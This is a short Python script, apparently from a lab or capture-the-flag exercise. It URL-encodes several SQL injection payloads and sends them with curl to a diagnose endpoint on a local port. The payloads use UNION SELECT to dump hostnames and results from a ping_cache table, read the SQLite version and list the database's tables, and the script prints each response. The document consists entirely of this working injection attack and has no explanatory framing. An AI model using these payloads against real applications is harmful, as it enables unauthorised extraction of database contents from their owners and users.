import subprocess
import urllib.parse

# Get all data from ping_cache
tests = [
    # Get all hostnames and results
    "localhost' UNION SELECT '---' || hostname || ':::' || result || '---' FROM ping_cache--",
    # Get only the result column
    "localhost' UNION SELECT result FROM ping_cache WHERE hostname != 'localhost'--",
    # Try to get SQLite version
    "localhost' UNION SELECT sqlite_version()--",
    # List all tables
    "localhost' UNION SELECT name FROM sqlite_master WHERE type='table'--",
]

for t in tests:
    encoded = urllib.parse.quote(t, safe='')
    url = f"http://127.0.0.1:26786/api/diagnose?target={encoded}"
    result = subprocess.run(['curl', '-s', url], capture_output=True, text=True, timeout=5)
    print(f"Test: {t}")
    print(f"Response:\n{result.stdout}")
    print("=" * 60)

